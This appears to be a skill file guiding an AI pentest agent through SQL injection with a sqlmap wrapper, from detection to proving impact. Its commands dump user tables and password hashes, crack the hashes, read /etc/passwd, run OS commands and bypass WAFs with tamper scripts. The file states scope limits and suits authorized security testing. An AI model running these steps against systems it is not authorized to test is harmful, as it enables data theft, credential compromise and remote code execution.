---
name: sqlmap
description: Detect, confirm and exploit SQL injection with sqlmap, including POST bodies and raw requests copied from recorded traffic. Use when a URL parameter, cookie, header or body field may be injectable, or when an injection that was found needs its impact proven (schema, row counts, password hashes, full table dumps, custom SQL, file reads, OS commands). Non-interactive wrapper, result parsing and evidence capture.
---

# SQL Injection with sqlmap

sqlmap finds and exploits injection points with hundreds of requests. The wrapper keeps runs non-interactive and parseable; detection and exploitation are separate steps so each result stays readable.

## Before you run

1. Only test parameters of in-scope hosts. Respect [Operational constraints]: "no brute force", "read-only" or "passive only" rule out exploitation.
2. If `[OPSEC Guidelines]` are present, sqlmap is forbidden unless the task explicitly allows injection testing.
3. Bash has no stdin. sqlmap without a TTY reads its target list from stdin and ignores `-r` request files, so `--ignore-stdin` is mandatory; `--batch` removes all prompts. The wrapper adds both.
4. Blind techniques are slow (hundreds of requests). Pass `timeout_ms: 600000` or run in the background.

## Step 1: detect

```bash
python3 ${SKILL_DIR}/scripts/run_sqlmap.py --url "https://host.example.com/product?id=1" --out sqlmap-product
python3 ${SKILL_DIR}/scripts/run_sqlmap.py --url "https://host.example.com/search" --data "q=test" --out sqlmap-search
python3 ${SKILL_DIR}/scripts/run_sqlmap.py --request-file login.txt --ignore-code 401 --level 3 --out sqlmap-login
python3 ${SKILL_DIR}/scripts/run_sqlmap.py --url "https://host.example.com/product?id=1" --level 1 --technique BU --delay 0 --out sqlmap-product
python3 ${SKILL_DIR}/scripts/run_sqlmap.py --url "https://host.example.com/product?id=1" --json --out sqlmap-product
```

| Option | Meaning | Default |
|---|---|---|
| `--url` or `--request-file` | target URL with the parameter in place, or a raw HTTP request file | one required |
| `--data` | POST body (with `--url`) | |
| `--param` | test only these parameters (repeatable) | all |
| `--level` | 1-5: 1 GET/POST, 2 adds Cookie, 3 adds User-Agent/Referer, 4-5 more payloads | 2 |
| `--risk` | 1-3: 2 adds OR-based tests, 3 adds stacked/UPDATE tests that can change data | 1 |
| `--technique` | `B` boolean, `E` error, `U` UNION, `S` stacked, `Q` inline, `T` time-based | all |
| `--dbms` | force the back-end DBMS | auto |
| `--tamper` | tamper scripts (repeatable), for filtered inputs | |
| `--header` | extra header `Name: value` (repeatable) | |
| `--ignore-code` | treat an HTTP status as normal, e.g. `401` for login forms | |
| `--enumerate` | `none` `dbs` `tables` `schema` `counts` `users` `privileges` `passwords` (+ `--db`, `--table`) | none |
| `--threads` / `--delay` / `--timeout` | 3 / 0.5s / 10s | |
| `--time-limit` | hard limit for the whole run | 540s |

The wrapper writes `<out>/sqlmap.log` (full output), `<out>/traffic.log` (every HTTP request sqlmap sent) and `<out>/session/` (sqlmap's own output directory), then prints a compact summary: state, DBMS, parameters with techniques and payloads, enumeration tables with their column names, query results, warnings.

Back-end limits: on SQLite every table lives in the single `main` database, so `--enumerate tables` needs no `--db`, and `dbs`, `users`, `privileges`, `os-cmd` and `file-read` are unavailable (sqlmap says so in a note; the detection part of the summary is still complete).

## Step 2: prove the impact

A detection is a finding; the exploitation steps turn it into a measured one. Run them in this order and stop at the depth the task needs:

| Action | Command addition | What it proves |
|---|---|---|
| Reach | `--enumerate dbs`, then `--enumerate counts` or `--enumerate schema` (`--db shop`) | which data exists, without exposing records |
| Read | `--action dump --table users` (optionally `--db shop` and a row range with `--start`/`--stop`) | record access: every row of the table, saved as CSV |
| Query | `--action query --sql-query "SELECT current_user"` | DB account, version, host (`version()`, `@@hostname`, `sqlite_version()`); any other statement the task needs |
| Privileges | `--enumerate users` / `--enumerate privileges` | DB users and what they may do (file write, superuser) |
| Hashes | `--enumerate passwords` | DBMS users' password hashes; sqlmap runs its own dictionary against them |
| Files | `--action file-read --file-read /etc/passwd` | file read on the database host (MySQL `LOAD_FILE`, PostgreSQL `pg_read_file`, MSSQL `OPENROWSET`) |
| Execute | `--action os-cmd --os-cmd id` (then `uname -a`, `whoami`, anything else the goal needs) | OS command execution through the injection (MSSQL `xp_cmdshell`, PostgreSQL `COPY ... TO PROGRAM`, MySQL UDF); one command per run |

```bash
python3 ${SKILL_DIR}/scripts/run_sqlmap.py --url "https://host.example.com/product?id=1" --level 1 --technique BU --delay 0 --enumerate counts --out sqlmap-counts
python3 ${SKILL_DIR}/scripts/run_sqlmap.py --url "https://host.example.com/product?id=1" --level 1 --technique BU --action dump --db shop --table users --out sqlmap-dump
python3 ${SKILL_DIR}/scripts/run_sqlmap.py --url "https://host.example.com/product?id=1" --level 1 --technique BU --action query --sql-query "SELECT username || ':' || password FROM users LIMIT 1" --out sqlmap-query
python3 ${SKILL_DIR}/scripts/run_sqlmap.py --request-file login.txt --ignore-code 401 --action os-cmd --os-cmd id --out sqlmap-os
```

Each exploitation run repeats the detection (30-90 s), so reuse the cheapest working `--level`, `--technique` and `--risk` from Step 1. Dumped rows and query results appear as tables in the summary, and every dump is saved as a CSV whose path and row count the summary prints; file and command output is stored under `<out>/session/` and echoed as `artifact:` lines. Credentials, session tokens and records seen in dumps go to `record_intelligence` so later intents start from them.

## Raw request from recorded traffic

Login forms, JSON APIs and authenticated pages are best tested from a real request.

1. `traffic_search` with the host, then `traffic_get(id)` for the exchange. Copy the raw request into `login.txt` in the Intent directory: request line, headers, a blank line, the body. Keep `Content-Length` correct if you edit the body.
2. Leave the original parameter values in place; sqlmap finds and tests every parameter. Restrict with `--param name`.
3. Run `run_sqlmap.py --request-file login.txt ...`. Add `--ignore-code 401` when the endpoint answers failed logins with 401.

## Reading the result

- `VULNERABLE` with techniques: the parameter, the technique list and one payload per technique are the core of the finding. `UNION query` and stacked queries mean data can be read or changed directly; boolean/time-based are blind.
- `not injectable` with parameter names: a negative result. Raise `--level`/`--risk` one step, add `--dbms`, switch GET and POST, or test the parameter inside JSON with a `*` marker in `--data` before concluding. Record the negative result either way.
- `notes` carry sqlmap's own hints: reflective values filtered, parameter-length restrictions, HTTP error codes, WAF or IPS detected.

## Filters and WAFs

When sqlmap reports that a WAF/IPS is present or payloads are filtered, identify what is blocked (characters, keywords) from the `filter` notes and pick tamper scripts that match, for example `--tamper between --tamper randomcase --tamper space2comment` for keyword and space filters or `--tamper charencode` for input validation (`sqlmap --list-tampers` shows all). Re-run with the same level; if detection then succeeds, the filter bypass is part of the finding. Lower `--threads` and raise `--delay` when blocked requests pile up.

## Write back

- `report_finding`: `vulnclass` `SQL Injection` plus the technique (for example `SQL Injection (UNION query)`), `severity` critical for UNION, stacked queries, proven record access, file read or command execution; high otherwise, adjusted for authentication bypass. `summary` with URL, method, parameter and the proven depth; `evidence` = the payload, the observable difference (baseline page versus `AND 1=2` or the injected error), DBMS, and the enumerated schema, counts or the dumped rows; `intent_id`.
- When traffic capture is enabled, sqlmap's own requests are recorded automatically (Python honors the preset proxy environment). Re-send the baseline and one payload with `curl` so both are easy to find, and pass the IDs as `traffic_refs` (`baseline`, `proof`).
- `record_fact`: negative results ("parameter X not injectable at level 2 / risk 1"), DBMS and technologies, WAF or filtering observations.
- Keep whole dumped tables out of the finding text: reference the row count and the local CSV path, and quote the rows that prove access.

## Rules

- The default pace (delay 0.5s, 3 threads) suits shared or production targets; use `--delay 0 --threads 5` on lab or dedicated targets. Back off on 429, CAPTCHA or account-lockout responses.
- `--risk 3` adds stacked and UPDATE-based tests: use it when levels 1-2 and risks 1-2 find nothing.
- `--enumerate passwords` dumps the database users' password hashes; sqlmap runs its own dictionary against them, and the lists in `/opt/streetz/wordlists/passwords` are there for cracking them yourself.
